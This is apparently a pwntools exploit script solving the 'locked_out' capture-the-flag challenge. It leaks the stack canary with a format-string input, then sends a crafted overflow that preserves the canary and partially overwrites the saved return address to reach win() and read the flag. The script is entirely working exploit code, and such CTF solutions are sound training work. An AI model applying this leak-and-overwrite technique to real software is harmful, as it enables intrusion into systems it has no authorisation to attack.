#!/usr/bin/env python3
from pwn import *
import re

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"

BIN = args.BIN or "./locked_out"
HOST = args.HOST or "locked-out-df0cd1c369a1d617-global.challs.brunnerne.xyz"
PORT = int(args.PORT or 1337)


def start():
    if args.LOCAL:
        return process(BIN)
    return remote(HOST, PORT, ssl=True, sni=HOST)


def main():
    io = start()

    # The program forcibly terminates the input string at byte 4, but %9$p
    # fits and prints the stack canary.
    io.recvuntil(b"Please enter PIN: ")
    io.send(b"%9$p")
    leak = io.recvuntil(b"Please enter PIN: ")
    match = re.search(rb"0x([0-9a-f]+) is wrong!", leak)
    if not match:
        log.failure(f"canary leak failed: {leak!r}")
        return
    canary = int(match.group(1), 16)
    log.success(f"canary = {canary:#x}")

    # Leave the fourth and final attempt for the overwrite.
    io.sendline(b"0")
    io.recvuntil(b"Please enter PIN: ")
    io.sendline(b"0")
    io.recvuntil(b"Please enter PIN: ")

    # play()'s layout from the input buffer is:
    #   0x00: PIN string[4]
    #   0x08: tries-left (set to 1, then decremented to 0)
    #   0x0c: stack canary
    #   0x14: saved RBP
    #   0x1c: saved RIP low byte
    # The original return address is main+0x1c (..13bf); changing bf to da
    # redirects it to win() (..13da), while preserving PIE's other bytes.
    payload = (
        b"0000"
        + b"A" * 4
        + p32(1)
        + p64(canary)
        + b"B" * 8
        + b"\xda"
    )
    assert len(payload) == 29
    io.send(payload)

    io.recvuntil(b"brunner{")
    flag = b"brunner{" + io.recvuntil(b"}")
    log.success(flag.decode(errors="replace"))


if __name__ == "__main__":
    main()
